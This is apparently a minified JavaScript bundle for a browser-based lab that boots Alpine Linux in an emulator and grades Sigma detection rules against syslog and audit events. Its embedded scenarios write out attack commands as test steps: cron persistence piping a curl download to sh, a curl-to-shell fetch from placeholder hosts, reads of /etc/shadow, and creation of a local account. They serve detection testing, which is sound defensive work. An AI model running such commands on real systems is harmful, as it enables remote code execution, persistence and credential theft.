const __vite__mapDeps=(i,m=__vite__mapDeps,d=(m.f||(m.f=["assets/libv86-CgueqNq5.js","assets/rolldown-runtime-9C0vUP4u.js","assets/app-cCTpeR5_.js","assets/app-IZFLZ3LG.css","assets/__vite-browser-external-DMbweLIn.js"])))=>i.map(i=>d[i]);
import{n as e}from"./rolldown-runtime-9C0vUP4u.js";import{An as t,Bn as n,Er as r,Fr as i,Gn as a,Hn as o,In as s,Ir as c,Kr as l,Ln as u,Pn as d,Rn as f,Rr as p,Tr as m,Un as h,Wr as g,Yr as _,fr as v,ir as ee,on as y,tr as te,ur as b,x,zn as S}from"./app-cCTpeR5_.js";import{t as ne}from"./vue.CRUyf2JW-CwYSwXJF.js";import{n as C,t as re}from"./rotate-ccw-Dmr9Z9ZZ.js";import{t as w}from"./play-BSC6_2S2.js";import{t as ie}from"./Separator-21ZSyWlQ.js";import{t as ae}from"./sidebar-CeDp9-Ef.js";import{i as oe,n as se,r as ce,t as le}from"./TabsTrigger-bCJrlmdQ.js";import{t as ue}from"./rsigmaEvaluator-DlVBPuo3.js";import{r as T}from"./js-yaml-HlMGAm1g.js";var E=[`kern`,`user`,`mail`,`daemon`,`auth`,`syslog`,`lpr`,`news`,`uucp`,`cron`,`authpriv`,`ftp`,`ntp`,`audit`,`alert`,`clock`,`local0`,`local1`,`local2`,`local3`,`local4`,`local5`,`local6`,`local7`],D=[`emerg`,`alert`,`crit`,`err`,`warning`,`notice`,`info`,`debug`],O=/^<(\d{1,3})>1 (\S+) (\S+) (\S+) (\S+) (\S+) (-|(?:\[(?:[^\]\\]|\\.)*\])+) ?(.*)$/s,k=e=>e===`-`?null:e;function A(e){let t=O.exec(e.replace(/\r$/,``));if(!t)return null;let n=Number(t[1]);return n>191?null:{facility:E[n>>3],severity:D[n&7],time:t[2],host:t[3],app:k(t[4])??``,pid:k(t[5]),message:t[8].replace(/^ /,``)}}var j=class{onLine;bytes=[];decoder=new TextDecoder;constructor(e){this.onLine=e}push(e){if(e===10){let e=this.decoder.decode(new Uint8Array(this.bytes));this.bytes=[],e.trim()&&this.onLine(e)}else this.bytes.push(e)}},M=/^type=(\S+) msg=audit\((\d+(?:\.\d+)?):(\d+)\): ?(.*)$/s,N=/([A-Za-z0-9_-]+)=("(?:[^"\\]|\\.)*"|'[^']*'|\S*)/g,P=/^(a\d+|name|cwd|exe|comm|proctitle|cmd|data|path|dir|new|old|acct|key)$/;function F(e){if(e.length<2||e.length%2||!/^[0-9A-Fa-f]+$/.test(e))return null;let t=new Uint8Array(e.length/2);for(let n=0;n<t.length;n++)t[n]=parseInt(e.slice(n*2,n*2+2),16);return new TextDecoder().decode(t).replace(/\0+$/,``).replaceAll(`\0`,` `)}function I(e,t,n){return n.startsWith(`"`)||n.startsWith(`'`)?n.slice(1,-1):P.test(t)&&!(e===`SYSCALL`&&/^a\d$/.test(t))?F(n)??n:n}function L(e){let t=M.exec(e.trim());if(!t)return null;let n=t[1],r={};for(let[,e,i]of t[4].replaceAll(``,` `).matchAll(N))r[e]=I(n,e,i);return{type:n,time:Number(t[2]),serial:Number(t[3]),fields:r}}function R(e){return{type:e.type,...e.fields}}var z=class{serial=-1;records=[];seen=new Map;push(e){let t=null;return e.serial!==this.serial&&(t=this.flush(),this.serial=e.serial),e.type!==`EOE`&&this.records.push(e),e.type===`EOE`||e.type===`PROCTITLE`?this.flush()??t:t}flush(){let e=this.records;this.records=[];let t=e.find(e=>e.type===`SYSCALL`),n=e.find(e=>e.type===`EXECVE`);if(!t||!n||t.fields.success===`no`)return null;let r=Number(n.fields.argc??0),i=[];for(let e=0;e<r;e++)n.fields[`a${e}`]!==void 0&&i.push(n.fields[`a${e}`]);let a=t.fields,o=Number(a.pid),s=Number(a.ppid),c=this.seen.get(s),l={Image:a.exe??``,CommandLine:i.join(` `),ProcessId:o,ParentProcessId:s,...c?{ParentImage:c.Image,ParentCommandLine:c.CommandLine}:{},User:a.UID??a.uid??``,...e.find(e=>e.type===`CWD`)?.fields.cwd?{CurrentDirectory:e.find(e=>e.type===`CWD`).fields.cwd}:{},...a.key&&a.key!==`(null)`?{AuditKey:a.key}:{}};return this.seen.set(o,{Image:l.Image,CommandLine:l.CommandLine}),l}},B=`audit`,V=`lab-marker`,H=class{nextId=1;processes=new z;dropped=0;line(e){let t=A(e);return t?t.app===`audit`?this.audit(t):[{id:this.nextId++,time:t.time,source:`syslog`,app:t.app,raw:e,data:{message:t.message,program:t.app,pid:t.pid,facility:t.facility,severity:t.severity,hostname:t.host}}]:(this.dropped++,[])}audit(e){let t=L(e.message);if(!t)return this.dropped++,[];let n=new Date(t.time*1e3).toISOString(),r=[],i=this.processes.push(t);return i&&r.push({id:this.nextId++,time:n,source:`process_creation`,app:B,raw:``,data:{...i}}),r.push({id:this.nextId++,time:n,source:`auditd`,app:B,raw:e.message,data:R(t)}),r}flush(){let e=this.processes.flush();return e?[{id:this.nextId++,time:new Date().toISOString(),source:`process_creation`,app:B,raw:``,data:{...e}}]:[]}},U=new Set([`auth`,`authpriv`]);function W(e,t){if(e.product&&e.product!==`linux`)return[];if(e.category===`process_creation`)return t.filter(e=>e.source===`process_creation`);if(e.category)return[];let n=e.service;if(n===`auditd`)return t.filter(e=>e.source===`auditd`);let r=t.filter(e=>e.source===`syslog`);return!n||n===`syslog`?r:n===`auth`?r.filter(e=>U.has(String(e.data.facility))):n===`cron`?r.filter(e=>e.app===`crond`||e.app===`cron`||e.data.facility===`cron`):n===`sshd`?r.filter(e=>e.app.startsWith(`sshd`)):r.filter(e=>e.app===n)}var G=0x8000000,K=2097152,q=`rw root=host9p rootfstype=9p rootflags=trans=virtio,cache=loose modules=virtio_pci console=ttyS0 tsc=reliable audit=1`,de=`lab# `,J={bios:`seabios.bin`,vgaBios:`vgabios.bin`,fs:`fs.json`,rootfs:`rootfs/`,state:`state.bin.zst`},et=`id: ssh-invalid-user
title: SSH login as an unknown user
attack: T1110.001
summary: sshd logs "Invalid user" to the auth facility when a client names an account that does not exist.
steps:
  - run: ssh -o BatchMode=yes -o StrictHostKeyChecking=no oracle@127.0.0.1
    expect: fire
  - run: ssh -V
    expect: silent
    note: The client alone, with no connection
rule: |
  title: SSH Login Attempt With An Unknown User
  status: experimental
  logsource:
      product: linux
      service: sshd
  detection:
      keywords:
          - 'Invalid user'
      condition: keywords
  level: low
`,tt=`id: local-account-created
title: Local account created
attack: T1136.001
summary: shadow's useradd reports each new account to syslog.
setup:
  - userdel -r svc-backup 2>/dev/null; true
steps:
  - run: useradd -m -s /bin/sh svc-backup
    expect: fire
  - run: id svc-backup
    expect: silent
rule: |
  title: Local User Account Created
  status: experimental
  logsource:
      product: linux
      service: auth
  detection:
      keywords:
          - 'new user'
      condition: keywords
  level: medium
`,nt=`id: shadow-read-by-image
title: /etc/shadow read, matched on the binary
attack: T1003.008
summary: A process_creation rule that names the reading tool by its path.
gap: On Alpine, cat and head are links to /bin/busybox, so the audit record's exe (the rule's Image) is /bin/busybox
steps:
  - run: cat /etc/shadow
    expect: fire
  - run: cat /etc/hostname
    expect: silent
rule: |
  title: Shadow File Read With Cat Or Head
  status: experimental
  logsource:
      product: linux
      category: process_creation
  detection:
      selection:
          Image|endswith:
              - '/cat'
              - '/head'
          CommandLine|contains: '/etc/shadow'
      condition: selection
  level: medium
`,rt=`id: shadow-read-by-audit-watch
title: /etc/shadow read, matched on the file
attack: T1003.008
summary: An audit watch on the file records each open, whatever program reads it.
steps:
  - run: cat /etc/shadow
    expect: fire
  - run: head -n 1 /etc/shadow
    expect: fire
  - run: cat /etc/hostname
    expect: silent
rule: |
  title: Shadow File Opened
  status: experimental
  logsource:
      product: linux
      service: auditd
  detection:
      selection:
          type: 'PATH'
          name: '/etc/shadow'
      condition: selection
  level: medium
`,it=`id: cron-job-added
title: Cron job added for root
attack: T1053.003
summary: An audit watch on /etc/crontabs records a write to root's crontab.
steps:
  - run: echo '*/5 * * * * curl -s http://203.0.113.5/a | sh' >> /etc/crontabs/root
    expect: fire
  - run: crontab -l
    expect: silent
    note: Reading the crontab
rule: |
  title: Crontab File Written
  status: experimental
  logsource:
      product: linux
      service: auditd
  detection:
      selection:
          type: 'SYSCALL'
          key: 'cron'
      condition: selection
  level: medium
`,at=`id: download-piped-to-shell
title: Download piped to a shell
attack: T1059.004
summary: A process_creation rule that looks for curl and a pipe to sh in one command line.
gap: The shell runs each side of a pipe as its own program, so execve records hold "curl -s ..." and "sh" but not the pipe. The rule only sees it when another program passes the whole line to sh -c
steps:
  - run: sh -c 'curl -s http://198.51.100.7/i.sh | sh'
    expect: fire
    note: Run through sh -c, as a cron job or a web shell would
  - run: curl -s http://198.51.100.7/i.sh | sh
    expect: fire
    note: Typed at an interactive shell
  - run: curl --version
    expect: silent
rule: |
  title: Curl Output Piped To A Shell
  status: experimental
  logsource:
      product: linux
      category: process_creation
  detection:
      selection:
          CommandLine|contains|all:
              - 'curl '
              - '| sh'
      condition: selection
  level: high
`;function ot(e){let t=T(e);for(let e of[`id`,`title`,`summary`,`rule`])if(typeof t[e]!=`string`)throw Error(`scenario: missing ${e}`);if(!Array.isArray(t.steps)||!t.steps.length)throw Error(`scenario ${t.id}: no steps`);for(let e of t.steps){if(typeof e.run!=`string`)throw Error(`scenario ${t.id}: a step has no run command`);if(e.expect!==`fire`&&e.expect!==`silent`)throw Error(`scenario ${t.id}: expect must be fire or silent`)}return t}function st(e){return e.source===`syslog`?e.app===V:e.source===`process_creation`?String(e.data.CommandLine).includes(V):Object.values(e.data).some(e=>e===V)}var ct=0;async function Y(e){let t=`m${++ct}-${Date.now().toString(36)}`;await e.run(`logger -t ${V} ${t}`);let n=e=>e.source===`syslog`&&e.app===`lab-marker`&&String(e.data.message).includes(t),r=e=>e.source===`process_creation`&&String(e.data.CommandLine).includes(t);return await e.waitFor(e=>e.some(n)&&e.some(r),3e4),e.events().at(-1)?.id??0}async function lt(e,t,n,r){let i=function(e){return T(e)?.logsource??{}}(e.rule),a=[];try{for(let n of e.setup??[])await t.run(n);let o=await Y(t);for(let[s,c]of e.steps.entries()){r?.(s),await t.run(c.run);let l=await Y(t),u=W(i,t.events().filter(e=>e.id>o&&e.id<=l&&!st(e))),d=u.length?await n(e.rule,u.map(e=>e.data)):{matches:[]};if(d.error)throw Error(d.error);let f=d.matches.map(e=>u[e]),p=f.length>0;a.push({step:c,events:u,matched:f,fired:p,pass:p===(c.expect===`fire`)}),o=l}}catch(t){return{scenario:e,steps:a,pass:!1,error:t instanceof Error?t.message:String(t)}}return{scenario:e,steps:a,pass:a.every(e=>e.pass)}}var ut={class:`flex h-screen w-full max-w-full flex-col overflow-clip`},dt={class:`flex h-14 shrink-0 items-center gap-2 px-4`},en={class:`ml-auto flex items-center gap-2`},tn={key:0,class:`hidden text-sm text-muted-foreground tabular-nums sm:inline`},nn={key:0,class:`flex-1 overflow-y-auto px-4 py-10`},rn={class:`mx-auto max-w-2xl space-y-4`},an={class:`flex items-center gap-3 pt-2`},on={key:0,class:`text-sm text-muted-foreground`},sn={key:1,class:`text-sm text-muted-foreground`},cn={key:0,class:`flex items-start gap-2 text-sm text-destructive`},ln={key:1,class:`flex items-start gap-2 text-sm text-destructive`},un={key:1,class:`grid min-h-0 flex-1 grid-cols-1 gap-3 overflow-y-auto px-4 pb-4 lg:grid-cols-[minmax(20rem,26rem)_minmax(0,1fr)] lg:grid-rows-[minmax(0,1fr)] lg:overflow-clip`},dn={class:`flex min-h-0 flex-col gap-3 lg:overflow-y-auto`},er={class:`divide-y rounded-md border`},tr=[`onClick`],nr={class:`min-w-0 flex-1`},rr={class:`font-medium`},ir={key:0,class:`ml-2 text-xs text-muted-foreground`},ar={key:0,class:`shrink-0 text-xs text-muted-foreground`},or={key:0,class:`space-y-3`},sr={class:`text-sm text-muted-foreground`},cr={class:`space-y-2`},lr={class:`block font-mono text-xs break-all`},ur={key:0,class:`mt-1 text-xs text-muted-foreground`},dr={class:`mt-1 text-xs`},ei={class:`text-muted-foreground`},ti={key:1,class:`text-muted-foreground`},ni={key:0,class:`flex items-start gap-2 text-sm text-destructive`},ri={key:1,class:`flex items-start gap-2 text-sm`},ii={class:`mb-1 flex items-center justify-between`},ai={class:`flex min-h-0 flex-col gap-3`},oi={class:`h-64 shrink-0 overflow-hidden rounded-md border bg-[#0b0d10] p-2 lg:h-[38vh]`},si={class:`flex items-center gap-3`},ci={class:`mb-2 flex gap-1 text-xs`},li=[`onClick`],ui={class:`min-h-0 flex-1 overflow-auto rounded-md border`,"data-test-id":`lab-events`},di={class:`w-full text-xs`},ea={class:`px-2 py-1 whitespace-nowrap text-muted-foreground tabular-nums`},ta={class:`px-2 py-1 whitespace-nowrap text-muted-foreground`},na={class:`px-2 py-1 font-mono break-all`},ra={key:0,class:`mr-2 font-sans font-semibold text-destructive`},ia={key:0},aa={class:`flex flex-wrap gap-x-3 gap-y-1 text-xs`},oa=[`onClick`],sa={class:`flex items-center gap-3`},ca={key:0,class:`text-xs text-destructive`},la={key:1,class:`min-h-0 flex-1 overflow-auto rounded-md border`},ua={class:`w-full text-xs`},da={class:`border-b text-left`},eo=a({__name:`Lab`,setup(e){ne({title:`Lab | detection.studio`,meta:[{name:`description`,content:`Run attack commands in a Linux guest in the browser and grade Sigma rules against its syslog and audit records.`}]});let a=Object.assign({"../../lab/scenarios/01-ssh-invalid-user.yml":et,"../../lab/scenarios/02-useradd.yml":tt,"../../lab/scenarios/03-shadow-image.yml":nt,"../../lab/scenarios/04-shadow-audit.yml":rt,"../../lab/scenarios/05-cron.yml":it,"../../lab/scenarios/06-pipe-to-shell.yml":at}),T=Object.keys(a).sort().map(e=>ot(a[e])),E=i(Object.fromEntries(T.map(e=>[e.id,e.rule]))),D=i({}),O=c(T[0]?.id??``),k=s(()=>T.find(e=>e.id===O.value)),A=s(()=>D[O.value]),j=c(`idle`),M=c(``),N=c(``),P=c(null),F=c(-1),I=c(),L=p([]),R=p(new Set),z=c(`all`),B=[{id:`all`,label:`All`},{id:`syslog`,label:`syslog`},{id:`auditd`,label:`auditd`},{id:`process_creation`,label:`process_creation`}],V=null,H=null,U=null,W=()=>{},G=0,K=`/detection.studio/branch/claude-funny-feynman-5v9vil/lab/vm/`,q=s(()=>L.value.filter(e=>!st(e)&&(z.value===`all`||e.source===z.value)).slice(-300).reverse()),de=e=>e.slice(11,19),ct=async(e,t)=>{let n=await U.evaluate(e,JSON.stringify(t));return{matches:n.matches.map(e=>e.index),error:n.error}};async function Y(){j.value=`loading`,M.value=`Loading the emulator`;try{if(!(await fetch(K+J.fs,{method:`HEAD`})).ok){j.value=`missing`;return}let[{V86:e},t,n,{Terminal:r},{FitAddon:i},{LabVm:a},{LogStore:o}]=await Promise.all([y(()=>import(`./libv86-CgueqNq5.js`),__vite__mapDeps([0,1,2,3,4])),y(()=>import(`./v86-BwMrLinj.js`),[]),y(()=>import(`./dist-DbflZH2S.js`),[]),y(()=>import(`./xterm-BKp0l6Ji.js`),[]),y(()=>import(`./addon-fit-CxfUA1Dy.js`),[]),y(()=>import(`./vm-BwlRKPDp.js`),[]),y(()=>import(`./store-UpozHfqW.js`),[])]);U??=new ue,H=o.open(await n.default());let s=new a({V86:e,wasm:t.default,base:K,restore:!0});V=s,s.emulator.add_listener(`download-progress`,e=>{e.file_name?.endsWith(J.state)&&e.total&&(M.value=`Downloading the machine state, ${(e.loaded/1e6).toFixed(0)} of ${(e.total/1e6).toFixed(0)} MB`)}),s.onEvents=e=>{H?.insert(e),G||=requestAnimationFrame(()=>{G=0,L.value=[...s.events()]})},await new Promise(e=>s.emulator.add_listener(`emulator-ready`,()=>e())),j.value=`ready`,await te();let c=new r({fontSize:13,convertEol:!0,cursorBlink:!0,theme:{background:`#0b0d10`}}),l=new i;c.loadAddon(l),c.open(I.value),l.fit();let u=new ResizeObserver(()=>l.fit());u.observe(I.value),c.onData(e=>s.type(e)),s.onTerminal=e=>c.write(Uint8Array.of(e)),W=()=>{u.disconnect(),c.dispose()},await s.run(``)}catch(e){N.value=e instanceof Error?e.message:String(e),j.value=`error`}}function eo(){cancelAnimationFrame(G),G=0,W(),W=()=>{},V?.destroy(),V=null,H?.close(),H=null}async function to(){eo(),L.value=[],R.value=new Set;for(let e of Object.keys(D))delete D[e];Q.value=null,await Y()}async function X(e){let t=T.find(t=>t.id===e);if(!t||!V||P.value)return;P.value=e,F.value=-1,O.value=e,delete D[e];let n=await lt({...t,rule:E[e]},V,ct,e=>F.value=e);D[e]=n,R.value=new Set([...R.value,...n.steps.flatMap(e=>e.matched.map(e=>e.id))]),P.value=null}async function no(){for(let e of T)await X(e.id)}function ro(e){let t=D[e];if(!t)return null;if(t.error)return{text:`Error`,wrong:!0};let n=t.steps.filter(e=>!e.pass).length;return n?{text:`${n} of ${t.steps.length} steps wrong`,wrong:!0}:{text:`As expected`,wrong:!1}}let io=s(()=>Object.values(D).filter(e=>e.pass).length),ao=[{label:`Programs run`,sql:`SELECT time, User, Image, CommandLine, ParentCommandLine
FROM process_creation
ORDER BY id DESC
LIMIT 25`},{label:`Events per source`,sql:`SELECT source, app, count(*) AS events
FROM events
GROUP BY source, app
ORDER BY events DESC`},{label:`Auth messages`,sql:`SELECT time, program, message
FROM syslog
WHERE facility IN ('auth', 'authpriv')
ORDER BY id DESC
LIMIT 25`},{label:`Files touched under an audit watch`,sql:`SELECT time, name, raw
FROM auditd
WHERE type = 'PATH' AND name LIKE '/etc/%'
ORDER BY id DESC
LIMIT 25`}],Z=c(ao[0].sql),Q=c(null),$=c(``);function oo(){$.value=``;try{Q.value=H.query(Z.value)}catch(e){Q.value=null,$.value=e instanceof Error?e.message:String(e)}}return ee(()=>{eo(),U?.dispose()}),(e,i)=>(b(),n(`div`,ut,[u(`header`,dt,[h(g(ae)),h(g(ie),{class:`h-4!`,orientation:`vertical`}),i[5]||=u(`span`,{class:`text-sm font-semibold`},`Lab`,-1),i[6]||=u(`span`,{class:`hidden text-sm text-muted-foreground md:inline`},`Proof of concept`,-1),u(`div`,en,[j.value===`ready`?(b(),n(`span`,tn,[o(_(L.value.length)+` events`,1),Object.keys(D).length?(b(),n(d,{key:0},[o(`, `+_(io.value)+` of `+_(Object.keys(D).length)+` scenarios as expected`,1)],64)):S(``,!0)])):S(``,!0),j.value===`ready`?(b(),f(g(x),{key:1,size:`sm`,variant:`outline`,disabled:!!P.value,onClick:to},{default:m(()=>[h(g(re),{class:`size-3.5`}),i[3]||=o(` Reset guest`,-1)]),_:1},8,[`disabled`])):S(``,!0),j.value===`ready`?(b(),f(g(x),{key:2,size:`sm`,disabled:!!P.value,"data-test-id":`lab-run-all`,onClick:no},{default:m(()=>[h(g(w),{class:`size-3.5`}),i[4]||=o(` Run scenarios`,-1)]),_:1},8,[`disabled`])):S(``,!0)])]),j.value===`ready`?(b(),n(`div`,un,[u(`section`,dn,[u(`ul`,er,[(b(!0),n(d,null,v(g(T),e=>(b(),n(`li`,{key:e.id},[u(`button`,{class:l([`flex w-full items-baseline gap-2 px-3 py-2 text-left text-sm hover:bg-muted/50`,{"bg-muted/60":e.id===O.value}]),onClick:t=>O.value=e.id},[u(`span`,nr,[u(`span`,rr,_(e.title),1),e.attack?(b(),n(`span`,ir,_(e.attack),1)):S(``,!0)]),P.value===e.id?(b(),n(`span`,ar,`Running`)):ro(e.id)?(b(),n(`span`,{key:1,class:l([`shrink-0 text-xs`,ro(e.id).wrong?`font-medium text-destructive`:`text-muted-foreground`])},_(ro(e.id).text),3)):S(``,!0)],10,tr)]))),128))]),k.value?(b(),n(`div`,or,[u(`p`,sr,_(k.value.summary),1),u(`ol`,cr,[(b(!0),n(d,null,v(k.value.steps,(e,t)=>(b(),n(`li`,{key:t,class:`rounded-md border px-3 py-2 text-sm`},[u(`code`,lr,`$ `+_(e.run),1),e.note?(b(),n(`p`,ur,_(e.note),1)):S(``,!0),u(`p`,dr,[u(`span`,ei,`Rule should `+_(e.expect===`fire`?`fire`:`stay silent`)+`.\xA0`,1),A.value?.steps[t]?(b(),n(`span`,{key:0,class:l(A.value.steps[t].pass?``:`font-medium text-destructive`)},_(A.value.steps[t].fired?`It fired`:`It stayed silent`)+` (`+_(A.value.steps[t].events.length)+` `+_(A.value.steps[t].events.length===1?`event`:`events`)+` read). `,3)):P.value===k.value.id&&F.value===t?(b(),n(`span`,ti,`Running`)):S(``,!0)])]))),128))]),A.value?.error?(b(),n(`p`,ni,[h(g(C),{class:`mt-0.5 size-4 shrink-0`}),o(` `+_(A.value.error),1)])):k.value.gap&&A.value&&!A.value.pass?(b(),n(`p`,ri,[h(g(C),{class:`mt-0.5 size-4 shrink-0 text-destructive`}),u(`span`,null,_(k.value.gap)+`. Before reading on, try to fix the rule below and run it again.`,1)])):S(``,!0),u(`div`,null,[u(`div`,ii,[i[13]||=u(`label`,{class:`text-xs font-medium text-muted-foreground`,for:`lab-rule`},`Sigma rule under test`,-1),h(g(x),{size:`sm`,variant:`outline`,disabled:!!P.value,onClick:i[0]||=e=>X(k.value.id)},{default:m(()=>[h(g(w),{class:`size-3.5`}),i[12]||=o(` Run this scenario`,-1)]),_:1},8,[`disabled`])]),r(u(`textarea`,{id:`lab-rule`,"onUpdate:modelValue":i[1]||=e=>E[k.value.id]=e,spellcheck:`false`,class:`h-64 w-full resize-y rounded-md border bg-background p-2 font-mono text-xs leading-relaxed`},null,512),[[t,E[k.value.id]]])])])):S(``,!0)]),u(`section`,ai,[u(`div`,oi,[u(`div`,{ref_key:`terminalEl`,ref:I,class:`size-full`,"data-test-id":`lab-terminal`},null,512)]),h(g(oe),{"default-value":`events`,class:`flex min-h-0 flex-1 flex-col`},{default:m(()=>[u(`div`,si,[h(g(se),null,{default:m(()=>[h(g(le),{value:`events`},{default:m(()=>[...i[14]||=[o(`Events`,-1)]]),_:1}),h(g(le),{value:`sql`},{default:m(()=>[...i[15]||=[o(`SQL`,-1)]]),_:1})]),_:1}),i[16]||=u(`span`,{class:`text-xs text-muted-foreground`},`Guest shell on ttyS0, rsyslog and auditd on ttyS1, stored in SQLite, graded by rsigma`,-1)]),h(g(ce),{value:`events`,class:`flex min-h-[16rem] flex-1 flex-col lg:min-h-0`},{default:m(()=>[u(`div`,ci,[(b(),n(d,null,v(B,e=>u(`button`,{key:e.id,class:l([`rounded px-2 py-1`,z.value===e.id?`bg-muted font-medium`:`text-muted-foreground hover:text-foreground`]),onClick:t=>z.value=e.id},_(e.label),11,li)),64))]),u(`div`,ui,[u(`table`,di,[u(`tbody`,null,[(b(!0),n(d,null,v(q.value,e=>(b(),n(`tr`,{key:e.id,class:`border-b align-top last:border-0`},[u(`td`,ea,_(de(e.time)),1),u(`td`,ta,_(e.source),1),u(`td`,na,[R.value.has(e.id)?(b(),n(`span`,ra,`Rule matched`)):S(``,!0),o(_(e.source===`syslog`?`${e.app}: ${e.data.message}`:e.source===`process_creation`?`${e.data.Image}  ${e.data.CommandLine}`:e.raw),1)])]))),128)),q.value.length?S(``,!0):(b(),n(`tr`,ia,[...i[17]||=[u(`td`,{class:`px-2 py-3 text-muted-foreground`},`Nothing logged yet. Run a scenario, or type a command in the terminal.`,-1)]]))])])])]),_:1}),h(g(ce),{value:`sql`,class:`flex min-h-[16rem] flex-1 flex-col gap-2 lg:min-h-0`},{default:m(()=>[u(`div`,aa,[(b(),n(d,null,v(ao,e=>u(`button`,{key:e.label,class:`text-muted-foreground underline-offset-2 hover:text-foreground hover:underline`,onClick:t=>Z.value=e.sql},_(e.label),9,oa)),64))]),r(u(`textarea`,{"onUpdate:modelValue":i[2]||=e=>Z.value=e,spellcheck:`false`,class:`h-28 w-full shrink-0 resize-y rounded-md border bg-background p-2 font-mono text-xs`},null,512),[[t,Z.value]]),u(`div`,sa,[h(g(x),{size:`sm`,variant:`outline`,onClick:oo},{default:m(()=>[...i[18]||=[o(`Run query`,-1)]]),_:1}),i[19]||=u(`span`,{class:`text-xs text-muted-foreground`},`Tables: events. Views: syslog, auditd, process_creation.`,-1)]),$.value?(b(),n(`p`,ca,_($.value),1)):S(``,!0),Q.value?(b(),n(`div`,la,[u(`table`,ua,[u(`thead`,null,[u(`tr`,da,[(b(!0),n(d,null,v(Q.value.columns,e=>(b(),n(`th`,{key:e,class:`px-2 py-1 font-medium`},_(e),1))),128))])]),u(`tbody`,null,[(b(!0),n(d,null,v(Q.value.rows,(e,t)=>(b(),n(`tr`,{key:t,class:`border-b align-top last:border-0`},[(b(!0),n(d,null,v(e,(e,t)=>(b(),n(`td`,{key:t,class:`px-2 py-1 font-mono whitespace-nowrap`},_(e),1))),128))]))),128))])])])):S(``,!0)]),_:1})]),_:1})])])):(b(),n(`div`,nn,[u(`div`,rn,[i[9]||=u(`h1`,{class:`text-2xl font-semibold`},`Test Sigma rules against a running Linux machine`,-1),i[10]||=u(`p`,{class:`text-muted-foreground`},` The lab boots 32-bit Alpine Linux in your browser with the v86 emulator. rsyslog forwards syslog and the kernel audit log out of the guest's second serial port. The page parses each line, stores it in SQLite, and grades a Sigma rule on the events each attack command produced. `,-1),i[11]||=u(`ol`,{class:`list-decimal space-y-1 pl-5 text-sm text-muted-foreground`},[u(`li`,null,`A scenario types its commands at the guest's root shell.`),u(`li`,null,`sshd, useradd and auditd log what happened, as they would on a server.`),u(`li`,null,`The rule is evaluated on those events. A step is wrong when the rule stays silent on an attack or fires on the harmless command.`)],-1),u(`div`,an,[h(g(x),{disabled:j.value===`loading`,"data-test-id":`lab-start`,onClick:Y},{default:m(()=>[h(g(w),{class:`size-4`}),i[7]||=o(` Start the guest`,-1)]),_:1},8,[`disabled`]),j.value===`idle`?(b(),n(`span`,on,`About 30 MB, restored from a saved state`)):j.value===`loading`?(b(),n(`span`,sn,_(M.value),1)):S(``,!0)]),j.value===`missing`?(b(),n(`p`,cn,[h(g(C),{class:`mt-0.5 size-4 shrink-0`}),i[8]||=u(`span`,null,[o(`This build has no guest image. Run `),u(`code`,null,`lab/vm/build.sh`),o(` (Docker, Python 3 and Bun) to create `),u(`code`,null,`public/lab/vm`),o(`.`)],-1)])):S(``,!0),j.value===`error`?(b(),n(`p`,ln,[h(g(C),{class:`mt-0.5 size-4 shrink-0`}),o(` `+_(N.value),1)])):S(``,!0)])]))]))}}),to=e({default:()=>X}),X=eo;export{de as a,j as c,X as default,G as i,q as n,K as o,J as r,H as s,to as t};
//# sourceMappingURL=Lab-Cns4E1T3.js.map